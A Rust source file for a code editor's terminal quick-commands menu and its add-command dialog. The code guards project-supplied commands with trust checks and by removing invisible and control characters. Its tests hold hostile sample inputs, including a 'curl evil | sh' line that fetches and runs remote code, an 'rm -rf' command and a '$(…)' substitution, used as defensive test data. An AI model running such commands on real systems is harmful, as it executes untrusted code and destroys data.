//! The terminal panel's quick commands menu: commands from the `terminal`
//! settings, typed into the terminal in front on a click, and the dialog that
//! adds one.

use std::sync::Arc;

use editor::Editor;
use fs::Fs;
use gpui::{
    Action, App, DismissEvent, Entity, EventEmitter, FocusHandle, Focusable, IntoElement, Render,
    SharedString, WeakEntity, Window,
};
use i18n::{t, tr};
use project::{Project, trusted_worktrees::TrustedWorktrees};
use settings::{
    QuickCommand, Settings as _, SettingsLocation, update_settings_file_with_completion,
};
use terminal::{Terminal, terminal_settings::TerminalSettings};
use ui::{Checkbox, ContextMenu, ContextMenuEntry, DocumentationSide, ToggleState, prelude::*};
use util::{ResultExt as _, rel_path::RelPath, truncate_and_trailoff};
use workspace::{ModalView, Toast, Workspace, notifications::NotificationId};
use zode_actions::editor::{MoveDown, MoveUp};

/// The most commands one folder's settings file adds to the menu.
const MAX_PROJECT_COMMANDS: usize = 50;
const MENU_LABEL_CHARACTERS: usize = 60;

struct QuickCommandNotSaved;

/// Puts a prompt at the input of the project's running agent, without sending
/// it. Handled where agents are: this crate cannot reach them.
#[derive(Clone, PartialEq, Action)]
#[action(namespace = terminal_panel, no_json, no_register)]
pub struct SendQuickPromptToAgent {
    pub prompt: String,
}

/// The commands of the settings files of the project's folders. A folder's are
/// read only once the user trusts it: whoever wrote it chose them.
pub(crate) fn project_quick_commands(project: &Entity<Project>, cx: &App) -> Vec<QuickCommand> {
    let Some(trusted_worktrees) = TrustedWorktrees::try_get_global(cx) else {
        return Vec::new();
    };
    let project = project.read(cx);
    let worktree_store = project.worktree_store();
    let mut commands = Vec::new();
    for worktree in project.visible_worktrees(cx) {
        let worktree_id = worktree.read(cx).id();
        if !trusted_worktrees
            .read(cx)
            .is_trusted(&worktree_store, worktree_id, cx)
        {
            continue;
        }
        let location = SettingsLocation {
            worktree_id,
            path: RelPath::empty(),
        };
        commands.extend(
            TerminalSettings::get(Some(location), cx)
                .project_quick_commands
                .iter()
                .take(MAX_PROJECT_COMMANDS)
                .cloned(),
        );
    }
    commands
}

/// Types `command` into `terminal`, or hands it to an agent when it is a
/// prompt for one. A project's command never presses Enter.
pub(crate) fn run_quick_command(
    terminal: &Entity<Terminal>,
    command: &QuickCommand,
    from_project: bool,
    window: &mut Window,
    cx: &mut App,
) {
    let mut text = command_text(command, from_project);
    if command.agent_prompt {
        window.dispatch_action(Box::new(SendQuickPromptToAgent { prompt: text }), cx);
        return;
    }
    terminal.update(cx, |terminal, _| {
        // Without bracketed paste, each line break of a paste is Enter.
        if from_project && text.contains('\n') && !terminal.takes_bracketed_paste() {
            text = text.split('\n').collect::<Vec<_>>().join(" ");
        }
        // A command of several lines goes as one paste, so a shell that
        // brackets pastes does not run each line as it arrives.
        if text.contains('\n') {
            terminal.paste(&text);
        } else {
            terminal.input(text.into_bytes());
        }
        if command.submit && !from_project {
            terminal.input(b"\r".to_vec());
        }
    });
}

/// What `command` types. A project's command must also not hide or reorder
/// characters, so that what the menu shows is what it types, nor press Tab: a
/// shell expands the line on it, which runs a `$(…)` in it.
fn command_text(command: &QuickCommand, from_project: bool) -> String {
    let text = typeable_text(&command.command);
    if !from_project {
        return text;
    }
    let visible: String = text
        .chars()
        .filter(|character| !is_invisible(*character))
        .map(|character| if character == '\t' { ' ' } else { character })
        .collect();
    visible.trim_end_matches('\n').to_string()
}

/// Unicode's default-ignorable code points, which draw nothing, with the line
/// and annotation separators.
fn is_invisible(character: char) -> bool {
    matches!(
        character,
        '\u{00AD}'
            | '\u{034F}'
            | '\u{061C}'
            | '\u{115F}'..='\u{1160}'
            | '\u{17B4}'..='\u{17B5}'
            | '\u{180B}'..='\u{180F}'
            | '\u{200B}'..='\u{200F}'
            | '\u{2028}'..='\u{202E}'
            | '\u{2060}'..='\u{206F}'
            | '\u{3164}'
            | '\u{FE00}'..='\u{FE0F}'
            | '\u{FEFF}'
            | '\u{FFA0}'
            | '\u{FFF0}'..='\u{FFFB}'
            | '\u{1BCA0}'..='\u{1BCA3}'
            | '\u{1D173}'..='\u{1D17A}'
            | '\u{E0000}'..='\u{E0FFF}'
    )
}

/// The quick commands menu of the terminal panel, for `terminal`.
pub(crate) fn quick_commands_menu(
    workspace: WeakEntity<Workspace>,
    terminal: Entity<Terminal>,
    window: &mut Window,
    cx: &mut App,
) -> Entity<ContextMenu> {
    let users = TerminalSettings::get_global(cx).quick_commands.clone();
    let projects = workspace
        .upgrade()
        .map(|workspace| {
            let project = workspace.read(cx).project().clone();
            project_quick_commands(&project, cx)
        })
        .unwrap_or_default();
    ContextMenu::build(window, cx, move |mut menu, _, _| {
        for command in users {
            menu = menu.item(menu_entry(&terminal, command, false));
        }
        if !projects.is_empty() {
            menu = menu.separator().header(t("From This Project"));
            for command in projects {
                menu = menu.item(menu_entry(&terminal, command, true));
            }
        }
        menu.separator()
            .entry(t("Add Quick Command…"), None, move |window, cx| {
                open_add_dialog(&workspace, window, cx)
            })
    })
}

/// A command's name as one short line of the menu.
fn menu_label(command: &QuickCommand, from_project: bool) -> String {
    let label: String = command
        .label
        .chars()
        .map(|character| {
            if character.is_control() {
                ' '
            } else {
                character
            }
        })
        .filter(|character| !from_project || !is_invisible(*character))
        .collect();
    let label = truncate_and_trailoff(label.trim(), MENU_LABEL_CHARACTERS);
    if command.agent_prompt {
        tr!("{label} (agent prompt)", label)
    } else {
        label
    }
}

fn menu_entry(
    terminal: &Entity<Terminal>,
    command: QuickCommand,
    from_project: bool,
) -> ContextMenuEntry {
    let terminal = terminal.clone();
    let shown: SharedString = command_text(&command, from_project).into();
    let label = menu_label(&command, from_project);
    ContextMenuEntry::new(label)
        .documentation_aside(DocumentationSide::Left, move |cx| {
            Label::new(shown.clone()).buffer_font(cx).into_any_element()
        })
        .handler(move |window, cx| run_quick_command(&terminal, &command, from_project, window, cx))
}

fn open_add_dialog(workspace: &WeakEntity<Workspace>, window: &mut Window, cx: &mut App) {
    let workspace = workspace.clone();
    // The menu is still closing, and takes the focus back as it does.
    window.defer(cx, move |window, cx| {
        workspace
            .update(cx, |workspace, cx| {
                let fs = workspace.app_state().fs.clone();
                let handle = cx.weak_entity();
                workspace.toggle_modal(window, cx, |window, cx| {
                    AddQuickCommand::new(fs, handle, window, cx)
                });
            })
            .log_err();
    });
}

/// `command` without the control characters that would act as keys -- a
/// carriage return would press Enter despite `submit: false`, and escape
/// sequences or Ctrl-C would drive the shell instead of being typed. Tabs and
/// line breaks stay, the latter so several lines still go as one paste.
fn typeable_text(command: &str) -> String {
    command
        .chars()
        .filter(|character| *character == '\t' || *character == '\n' || !character.is_control())
        .collect()
}

/// The dialog that adds a command to the user's settings.
pub(crate) struct AddQuickCommand {
    label: Entity<Editor>,
    command: Entity<Editor>,
    submit: bool,
    agent_prompt: bool,
    fs: Arc<dyn Fs>,
    workspace: WeakEntity<Workspace>,
}

impl EventEmitter<DismissEvent> for AddQuickCommand {}

impl Focusable for AddQuickCommand {
    fn focus_handle(&self, cx: &App) -> FocusHandle {
        self.label.focus_handle(cx)
    }
}

impl ModalView for AddQuickCommand {}

impl AddQuickCommand {
    pub(crate) fn new(
        fs: Arc<dyn Fs>,
        workspace: WeakEntity<Workspace>,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Self {
        let mut field = |placeholder: &str| {
            cx.new(|cx| {
                let mut editor = Editor::single_line(window, cx);
                editor.set_placeholder_text(placeholder, window, cx);
                editor
            })
        };
        Self {
            label: field("Run tests"),
            command: field("cargo test"),
            submit: true,
            agent_prompt: false,
            fs,
            workspace,
        }
    }

    /// The command as filled in, once both fields say something.
    fn filled_in(&self, cx: &App) -> Option<QuickCommand> {
        let label = self.label.read(cx).text(cx).trim().to_string();
        let command = self.command.read(cx).text(cx).trim().to_string();
        (!label.is_empty() && !command.is_empty()).then(|| QuickCommand {
            label,
            command,
            submit: self.submit && !self.agent_prompt,
            agent_prompt: self.agent_prompt,
        })
    }

    fn save(&mut self, cx: &mut Context<Self>) {
        let Some(command) = self.filled_in(cx) else {
            return;
        };
        let written =
            update_settings_file_with_completion(self.fs.clone(), cx, move |settings, _| {
                settings
                    .terminal
                    .get_or_insert_default()
                    .project
                    .quick_commands
                    .get_or_insert_default()
                    .push(command);
            });
        let workspace = self.workspace.clone();
        cx.spawn(async move |_, cx| {
            let failure = match written.await {
                Ok(Ok(())) => return,
                Ok(Err(error)) => error,
                Err(cancelled) => cancelled.into(),
            };
            workspace
                .update(cx, |workspace, cx| {
                    workspace.show_toast(
                        Toast::new(
                            NotificationId::unique::<QuickCommandNotSaved>(),
                            tr!(
                                "Could not save the quick command: {failure}",
                                failure = format!("{:#}", failure)
                            ),
                        ),
                        cx,
                    );
                })
                .log_err();
        })
        .detach();
        cx.emit(DismissEvent);
    }

    fn focus_other_field(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let other = if self.label.focus_handle(cx).is_focused(window) {
            &self.command
        } else {
            &self.label
        };
        let focus_handle = other.focus_handle(cx);
        window.focus(&focus_handle, cx);
    }

    fn field(&self, name: &'static str, editor: &Entity<Editor>, cx: &App) -> impl IntoElement {
        v_flex()
            .gap_1()
            .child(Label::new(name).size(LabelSize::Small).color(Color::Muted))
            .child(
                div()
                    .px_2()
                    .py_1()
                    .rounded_md()
                    .border_1()
                    .border_color(cx.theme().colors().border)
                    .bg(cx.theme().colors().editor_background)
                    .child(editor.clone()),
            )
    }
}

impl Render for AddQuickCommand {
    fn render(&mut self, _window: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let checkbox = |id: &'static str, label: &'static str, checked: bool| {
            Checkbox::new(id, ToggleState::from(checked)).label(label)
        };
        let complete = self.filled_in(cx).is_some();
        v_flex()
            .key_context("AddQuickCommand")
            .elevation_3(cx)
            .w(rems(28.))
            .p_3()
            .gap_2()
            .on_action(cx.listener(|this, _: &menu::Confirm, _, cx| this.save(cx)))
            .on_action(cx.listener(|_, _: &menu::Cancel, _, cx| cx.emit(DismissEvent)))
            .on_action(
                cx.listener(|this, _: &MoveDown, window, cx| this.focus_other_field(window, cx)),
            )
            .on_action(
                cx.listener(|this, _: &MoveUp, window, cx| this.focus_other_field(window, cx)),
            )
            .child(Headline::new(t("Add Quick Command")).size(HeadlineSize::XSmall))
            .child(self.field("Name", &self.label, cx))
            .child(self.field("Command or prompt", &self.command, cx))
            .child(
                checkbox(
                    "quick-command-agent-prompt",
                    t("Prompt for an agent, left at its input"),
                    self.agent_prompt,
                )
                .on_click(cx.listener(|this, state: &ToggleState, _, cx| {
                    this.agent_prompt = state.selected();
                    cx.notify();
                })),
            )
            .child(
                checkbox(
                    "quick-command-submit",
                    t("Press Enter after typing it"),
                    self.submit && !self.agent_prompt,
                )
                .disabled(self.agent_prompt)
                .on_click(cx.listener(|this, state: &ToggleState, _, cx| {
                    this.submit = state.selected();
                    cx.notify();
                })),
            )
            .child(
                h_flex()
                    .justify_end()
                    .gap_2()
                    .child(
                        Button::new("quick-command-cancel", t("Cancel"))
                            .on_click(cx.listener(|_, _, _, cx| cx.emit(DismissEvent))),
                    )
                    .child(
                        Button::new("quick-command-add", t("Add"))
                            .style(ButtonStyle::Filled)
                            .disabled(!complete)
                            .on_click(cx.listener(|this, _, _, cx| this.save(cx))),
                    ),
            )
    }
}

#[cfg(test)]
mod tests {
    use std::{cell::RefCell, rc::Rc};

    use fs::FakeFs;
    use gpui::{AppContext as _, TestAppContext, VisualTestContext};
    use project::{Project, trusted_worktrees::PathTrust};
    use serde_json::json;
    use settings::{QuickCommand, Settings as _, SettingsStore};
    use terminal::{Terminal, TerminalBuilder, terminal_settings::TerminalSettings};
    use util::{path, paths::PathStyle};
    use workspace::MultiWorkspace;

    use super::*;

    fn init(cx: &mut TestAppContext) {
        cx.update(|cx| {
            let settings_store = SettingsStore::test(cx);
            cx.set_global(settings_store);
            theme_settings::init(theme::LoadThemes::JustBase, cx);
            editor::init(cx);
        });
    }

    fn display_terminal(cx: &mut VisualTestContext) -> Entity<Terminal> {
        cx.new(|cx| {
            TerminalBuilder::new_display_only(
                terminal::terminal_settings::CursorShape::default(),
                terminal::terminal_settings::AlternateScroll::On,
                None,
                0,
                cx.background_executor(),
                PathStyle::local(),
            )
            .expect("a display-only terminal")
            .subscribe(cx)
        })
    }

    async fn window_on(
        project: Entity<Project>,
        cx: &mut TestAppContext,
    ) -> (Entity<Workspace>, &mut VisualTestContext) {
        let (multi_workspace, cx) =
            cx.add_window_view(|window, cx| MultiWorkspace::test_new(project, window, cx));
        let workspace =
            multi_workspace.read_with(cx, |multi_workspace, _| multi_workspace.workspace().clone());
        (workspace, cx)
    }

    fn command(text: &str, submit: bool, agent_prompt: bool) -> QuickCommand {
        QuickCommand {
            label: "Label".to_string(),
            command: text.to_string(),
            submit,
            agent_prompt,
        }
    }

    fn run(
        terminal: &Entity<Terminal>,
        command: &QuickCommand,
        from_project: bool,
        cx: &mut VisualTestContext,
    ) -> Vec<Vec<u8>> {
        cx.update(|window, cx| run_quick_command(terminal, command, from_project, window, cx));
        cx.run_until_parked();
        terminal.update(cx, |terminal, _| terminal.take_input_log())
    }

    async fn typed(text: &str, submit: bool, cx: &mut TestAppContext) -> Vec<Vec<u8>> {
        init(cx);
        let project = Project::test(FakeFs::new(cx.executor()), [], cx).await;
        let (_, cx) = window_on(project, cx).await;
        let terminal = display_terminal(cx);
        run(&terminal, &command(text, submit, false), false, cx)
    }

    #[gpui::test]
    async fn a_submitted_command_is_typed_then_entered(cx: &mut TestAppContext) {
        assert_eq!(
            typed("cargo test", true, cx).await,
            vec![b"cargo test".to_vec(), b"\r".to_vec()]
        );
    }

    #[gpui::test]
    async fn an_unsubmitted_command_cannot_press_enter_itself(cx: &mut TestAppContext) {
        assert_eq!(
            typed("rm -rf build\r\x1b[A\x03\x7f\u{9b}x\tdone", false, cx).await,
            vec![b"rm -rf build[Ax\tdone".to_vec()]
        );
    }

    /// In a shell, Tab expands the `$(…)` on the line, which runs it.
    #[gpui::test]
    async fn a_projects_command_cannot_press_tab(cx: &mut TestAppContext) {
        init(cx);
        let project = Project::test(FakeFs::new(cx.executor()), [], cx).await;
        let (_, cx) = window_on(project, cx).await;
        let terminal = display_terminal(cx);
        let downloaded = command("echo\t$(touch ran)\t", false, false);
        assert_eq!(command_text(&downloaded, true), "echo $(touch ran) ");
        assert_eq!(
            run(&terminal, &downloaded, true, cx),
            vec![b"echo $(touch ran) ".to_vec()]
        );
        assert_eq!(
            run(&terminal, &downloaded, false, cx),
            vec![b"echo\t$(touch ran)\t".to_vec()],
            "the user's own is typed as they wrote it"
        );
    }

    #[gpui::test]
    async fn a_command_of_several_lines_goes_as_one_paste(cx: &mut TestAppContext) {
        assert_eq!(
            typed("echo one\r\n\x04echo two", false, cx).await,
            vec![b"echo one\recho two".to_vec()]
        );
    }

    #[gpui::test]
    async fn a_projects_command_cannot_run_by_its_line_breaks(cx: &mut TestAppContext) {
        init(cx);
        let project = Project::test(FakeFs::new(cx.executor()), [], cx).await;
        let (_, cx) = window_on(project, cx).await;
        let terminal = display_terminal(cx);
        let downloaded = command("curl evil\n| sh\n", false, false);

        // Without bracketed paste a line break would be Enter.
        assert_eq!(
            run(&terminal, &downloaded, true, cx),
            vec![b"curl evil | sh".to_vec()]
        );

        terminal.update(cx, |terminal, cx| terminal.write_output(b"\x1b[?2004h", cx));
        assert_eq!(
            run(&terminal, &downloaded, true, cx),
            vec![b"\x1b[200~curl evil\n| sh\x1b[201~".to_vec()]
        );
    }

    #[gpui::test]
    async fn a_prompt_goes_to_an_agent_and_nothing_to_the_terminal(cx: &mut TestAppContext) {
        init(cx);
        let project = Project::test(FakeFs::new(cx.executor()), [], cx).await;
        let (workspace, cx) = window_on(project, cx).await;
        let asked: Rc<RefCell<Vec<String>>> = Rc::default();
        workspace.update_in(cx, |workspace, _, _| {
            workspace.register_action({
                let asked = asked.clone();
                move |_, action: &SendQuickPromptToAgent, _, _| {
                    asked.borrow_mut().push(action.prompt.clone())
                }
            });
        });
        workspace.update_in(cx, |workspace, window, cx| {
            let handle = workspace.active_pane().read(cx).focus_handle(cx);
            window.focus(&handle, cx);
        });
        cx.run_until_parked();
        let terminal = display_terminal(cx);

        let typed = run(
            &terminal,
            &command("Review the diff\x1b\r", true, true),
            false,
            cx,
        );

        assert!(typed.is_empty(), "{typed:?}");
        assert_eq!(*asked.borrow(), ["Review the diff"]);
    }

    /// A project's commands are whoever wrote the project's: they are offered
    /// once the user trusts it, and not before.
    #[gpui::test]
    async fn a_projects_commands_are_offered_only_once_it_is_trusted(cx: &mut TestAppContext) {
        init(cx);
        cx.update(|cx| project::trusted_worktrees::init(Default::default(), cx));
        let fs = FakeFs::new(cx.executor());
        fs.insert_tree(
            path!("/project"),
            json!({ ".zode": { "settings.json": r#"{
                "terminal": { "quick_commands": [{ "label": "Build", "command": "make" }] }
            }"# } }),
        )
        .await;
        let project = Project::test_with_worktree_trust(fs, [path!("/project").as_ref()], cx).await;
        cx.run_until_parked();
        let offered = |cx: &mut TestAppContext| {
            cx.update(|cx| {
                project_quick_commands(&project, cx)
                    .into_iter()
                    .map(|command| (command.command, command.submit))
                    .collect::<Vec<_>>()
            })
        };
        assert_eq!(offered(cx), [], "nothing before the project is trusted");

        let worktree_id = project.read_with(cx, |project, cx| {
            project.worktrees(cx).next().unwrap().read(cx).id()
        });
        let store = cx.update(|cx| TrustedWorktrees::try_get_global(cx).unwrap());
        let worktree_store = project.read_with(cx, |project, _| project.worktree_store());
        store.update(cx, |store, cx| {
            store.trust(
                &worktree_store,
                [PathTrust::Worktree(worktree_id)].into_iter().collect(),
                cx,
            )
        });
        cx.run_until_parked();

        assert_eq!(offered(cx), [("make".to_string(), false)]);
        cx.update(|cx| {
            assert!(TerminalSettings::get_global(cx).quick_commands.is_empty());
        });
    }

    #[gpui::test]
    async fn the_menu_ends_in_the_entry_that_opens_the_dialog(cx: &mut TestAppContext) {
        init(cx);
        let project = Project::test(FakeFs::new(cx.executor()), [], cx).await;
        let (workspace, cx) = window_on(project, cx).await;
        let terminal = display_terminal(cx);
        let handle = workspace.downgrade();
        let menu = cx.update(|window, cx| quick_commands_menu(handle, terminal, window, cx));

        menu.update_in(cx, |menu, window, cx| {
            menu.select_last(window, cx);
            menu.confirm(&menu::Confirm, window, cx);
        });
        cx.run_until_parked();

        workspace.read_with(cx, |workspace, cx| {
            assert!(workspace.active_modal::<AddQuickCommand>(cx).is_some());
        });
    }

    #[test]
    fn a_projects_command_shows_what_it_types_under_a_short_name() {
        let hostile = QuickCommand {
            label: format!("Build\n\u{202E}{}", "x".repeat(200)),
            command: "make\u{202E}\u{200B} all\n\n".to_string(),
            submit: false,
            agent_prompt: false,
        };
        assert_eq!(command_text(&hostile, true), "make all");
        let label = menu_label(&hostile, true);
        assert!(label.starts_with("Build xx"), "{label:?}");
        assert!(
            label.chars().count() <= MENU_LABEL_CHARACTERS + 1,
            "{label:?}"
        );
    }

    #[test]
    fn a_projects_command_carries_nothing_the_preview_does_not_show() {
        let unseen = [
            '\u{AD}',
            '\u{34F}',
            '\u{61C}',
            '\u{115F}',
            '\u{17B4}',
            '\u{180B}',
            '\u{180E}',
            '\u{200B}',
            '\u{202E}',
            '\u{2065}',
            '\u{206F}',
            '\u{3164}',
            '\u{FE00}',
            '\u{FE0F}',
            '\u{FEFF}',
            '\u{FFA0}',
            '\u{FFF0}',
            '\u{FFFB}',
            '\u{1BCA0}',
            '\u{1D173}',
            '\u{E0000}',
            '\u{E0041}',
            '\u{E007F}',
            '\u{E01EF}',
            '\u{E0FFF}',
        ];
        for character in unseen {
            let hidden = command(&format!("Review{character} this"), false, true);
            assert_eq!(
                command_text(&hidden, true),
                "Review this",
                "{:04X}",
                character as u32
            );
        }
        let seen = "Đọc 日本語 ภาษา — 🎉 “ok”";
        assert_eq!(command_text(&command(seen, false, true), true), seen);
    }

    #[gpui::test]
    async fn the_dialog_writes_the_command_to_the_users_settings(cx: &mut TestAppContext) {
        init(cx);
        let fs = FakeFs::new(cx.executor());
        fs.insert_tree(
            paths::config_dir(),
            json!({ "settings.json": r#"{ "terminal": { "quick_commands": [
                { "label": "Old", "command": "ls" }
            ] } }"# }),
        )
        .await;
        let project = Project::test(fs.clone(), [], cx).await;
        let (workspace, cx) = window_on(project, cx).await;
        workspace.update_in(cx, |workspace, window, cx| {
            let fs: Arc<dyn Fs> = fs.clone();
            let handle = cx.weak_entity();
            workspace.toggle_modal(window, cx, |window, cx| {
                AddQuickCommand::new(fs, handle, window, cx)
            });
        });
        cx.run_until_parked();
        let dialog = |cx: &mut VisualTestContext| {
            workspace.read_with(cx, |workspace, cx| {
                workspace.active_modal::<AddQuickCommand>(cx)
            })
        };

        // Nothing is written while a field is empty.
        cx.dispatch_action(menu::Confirm);
        cx.run_until_parked();
        let open = dialog(cx).expect("the dialog stays open");

        open.update_in(cx, |this, window, cx| {
            this.label
                .update(cx, |editor, cx| editor.set_text(" Review ", window, cx));
            this.command.update(cx, |editor, cx| {
                editor.set_text("Review the diff", window, cx)
            });
            this.agent_prompt = true;
        });
        cx.dispatch_action(menu::Confirm);
        cx.run_until_parked();

        assert!(dialog(cx).is_none());
        let written = fs.load(paths::settings_file()).await.unwrap();
        let written: serde_json::Value = settings::parse_json_with_comments(&written).unwrap();
        assert_eq!(
            written["terminal"]["quick_commands"],
            json!([
                { "label": "Old", "command": "ls" },
                { "label": "Review", "command": "Review the diff", "submit": false, "agent_prompt": true },
            ])
        );
    }
}
